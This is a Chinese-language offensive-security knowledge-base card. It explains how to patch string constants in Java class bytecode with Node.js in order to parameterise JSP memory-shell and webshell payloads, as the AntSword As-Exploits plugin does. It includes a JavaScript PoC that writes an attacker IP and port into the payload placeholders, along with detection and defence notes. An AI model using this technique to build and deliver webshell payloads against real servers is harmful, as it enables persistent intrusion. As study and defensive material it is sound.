---
id: web-java-classloader-node-bytecode-constant-pool-string-patch
title: 无 Java 环境下用 Node 直接改 class 常量池字符串：定位 CONSTANT_Utf8 的 2 字节长度并原位替换，参数化 JSP/内存马字节码 payload
type: scenario
domain: web
path: web/java/classloader
technique: node-class-constant-pool-utf8-string-patch
tags:
- java
- bytecode
- class-file
- constant-pool
- payload-engineering
- antsword
- post-exploitation
- nodejs
- string-patch
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-20'
verification:
  verified_by: verifier-V967
  verified_at: '2026-11-20T07:08:34+08:00'
  notes: 已对照原文全文与16张图核对：01 模块流程图、02-09 As-Exploits 界面（基本信息/反弹Shell/内存马/管理/杀软识别）、10 常量池14种类型表、11 CONSTANT_Utf8_info 结构（tag=1/length 2字节/bytes）与卡一致；replaceClassStringVar 与原文代码逐行一致（indexOf 定位、oldpos-4 跳过 2 字节长度、decimalToHex 4 位、base64 回转），Base.genPayload 的 jsp 字节码替换/php 字符串替换分支与 core.request 发包描述一致。修正：常量池说明改为「字面量字节总在 Utf8 项、String_info 只是索引」并注明原文“第一次定义/第二次使用”为简化说法；保留 .length 仅 ASCII 成立的提示。dedup 相对 unsafe-defineAnonymousClass 与 overlong-utf8 javaagent 卡均为 related 不同技术。未设 affected_versions（原文无版本）。未复现。
url: /docs/web/java/classloader/web-java-classloader-node-bytecode-constant-pool-string-patch/
draft: false
kb_aliases:
- 无Java环境修改字节码
- replaceClassStringVar
- class 常量池字符串替换
- CONSTANT_Utf8 长度替换
- JSP payload 参数化
- 蚁剑 As-Exploits 字节码修改
---

## 一句话结论

只有 Node/蚁剑环境、没有 JDK 与 ASM 时，可用一小段 JS 直接在 class 文件（base64）字节流里定位 `CONSTANT_Utf8` 常量字符串（如 `targetIP`/`targetPORT` 占位符），把其 2 字节长度与内容原位替换后重新编码，即可把额外参数写进 JSP 内存马/冰蝎哥斯拉类字节码 payload。As-Exploits 插件正是用这种方式（`Base.genPayload` 对 jsp 类型逐个替换）完成 payload 参数化。

## 原理

- **class 常量池项结构**：每项以 1 字节 `tag` 开头。`CONSTANT_Utf8_info` 为 `tag=0x01` + `length`（2 字节，UTF-8 字节数）+ `bytes`（字符串内容）；`CONSTANT_String_info` 为 `tag=0x08` + 2 字节索引，指向对应的 Utf8 项。字符串字面量的字节总存放在 `Utf8` 项里，`String_info` 只是引用它的索引项（原文“第一次定义用 Utf8、第二次使用变 String_info”是简化说法），所以直接改 Utf8 项的长度和内容即可。结构上类似 PHP 序列化：类型标志 + 长度 + 内容（原文表格把 length 单位写成 bit，实际是 byte）。
- **替换算法**：base64 解码 class → 转 hex → 用目标字符串的 hex 做 `indexOf` 定位 → 因为 Utf8 项的长度字段固定在字符串内容之前 2 字节（4 个 hex 字符），把 `oldpos-4` 之前的部分、新长度的 4 位 hex、新内容 hex、原字符串之后的部分拼接 → 转回 base64。不需要完整解析 class，只改单个常量字符串时远比引入 ASM 轻量，可在浏览器/Node 环境运行。
- **为什么可行**：常量池长度字段只约束该 Utf8 项的字节数，JVM 校验时不要求内容语义；调用方按索引取字符串，所以原位替换长度+内容后 class 仍合法，逻辑里的占位符就变成了实际参数（IP/端口/密码/密钥）。
- **限制**：示例用 `indexOf` 只替换第一个匹配，目标字符串应唯一且为独立的 Utf8 常量；若同一字符串被多个项共享（如与类名/描述符共用 Utf8）或出现多次，需一并处理引用或全部替换；新内容按 UTF-8 字节数计长度（ASCII 占位符无此问题）；class 若带签名/完整性校验则不适用。

## 触发条件

- 需要把现成的 JSP/Java 字节码 payload（内存马、冰蝎/哥斯拉类）中的占位参数替换为目标值。
- 执行侧没有 Java 运行时/ASM（如蚁剑插件只运行 Node），只能做字节级修改。
- payload 以 base64 class 字节码形式提供，占位符是独立且唯一的 Utf8 常量。

## 利用步骤

1. 取得含占位符（如 `targetIP`、`targetPORT`）的 class 并 base64 编码。
2. 用 `replaceClassStringVar(content, 'targetIP', '<实际IP>')`、`replaceClassStringVar(content, 'targetPORT', '<实际端口>')` 依次替换。
3. 把结果作为 payload 发送（As-Exploits 中 Base.genPayload 对 jsp 类型自动逐个参数做字节码替换，php 类型则直接字符串替换；exploit 时经 `core.request({_: payload})` 发出）。
4. 目标端 ClassLoader/defineClass 加载后按新参数建立连接（如内存马连接 URL/密码）。

## PoC

```javascript
function replaceClassStringVar(b64code, oldvar, newvar) {
  let code = Buffer.from(b64code, 'base64');            // base64 解码
  let hexcode = code.toString('hex');                   // 转 hex
  let hexoldvar = Buffer.from(oldvar).toString('hex');  // 旧字符串 hex
  let oldpos = hexcode.indexOf(hexoldvar);
  if (oldpos > -1) {
    let newlength = decimalToHex(newvar.length, 4);     // 2 字节长度 = 4 位 hex
    let retcode = `${hexcode.slice(0, oldpos - 4)}${newlength}${Buffer.from(newvar).toString('hex')}${hexcode.slice(oldpos + hexoldvar.length)}`;
    return Buffer.from(retcode, 'hex').toString('base64');
  }
  return b64code;
}
function decimalToHex(d, padding) {
  let hex = Number(d).toString(16);
  padding = (typeof padding === 'undefined' || padding === null) ? 2 : padding;
  while (hex.length < padding) hex = '0' + hex;
  return hex;
}

let content = '<base64 class bytes>';
content = replaceClassStringVar(content, 'targetIP', '192.168.88.129');
content = replaceClassStringVar(content, 'targetPORT', '9999');
console.log(content);
```

说明：`oldpos - 4` 跳过的是 Utf8 项的 2 字节长度字段；`newlength` 用 `.length` 计算字节数，占位符为 ASCII 时成立。

## 变体与关联

- [[web-java-component-tomcat-standardcontext-servlet-memshell]]、[[web-java-component-tomcat-godzilla-filtershell-memshell]]：本技术服务的 JSP 内存马落点（Servlet/Filter 注册、noLog）。
- [[web-java-deserialization-templatesimpl-rome-javassist-payload-slimming]]：有 Java 环境时用 Javassist 生成/裁剪字节码的对照方案。
- [[web-java-classloader-jar-filter-class-patch-persistent-memshell]]：另一类直接改字节码的持久化马（Jar 内 Filter 替换）。
- 变体：同一思路可替换其它长度前缀字符串（如 payload 中的密钥、类名）；需替换多处时把 `indexOf` 改为循环或在字节层重建常量池索引。

## 检测与防御

- 检测：内存马排查时关注运行中的 Servlet/Filter 与磁盘文件不对应、URL/密码等字符串出现在无对应 class 文件的内存字节码中；结合 RASP/Agent 对 defineClass、Servlet 注册的监控。
- 防御：与内存马防御一致（限制 ClassLoader/defineClass 滥用、RASP 拦截动态注册）；对发布的 JAR/class 做签名与完整性校验，防止字节码被原位篡改。
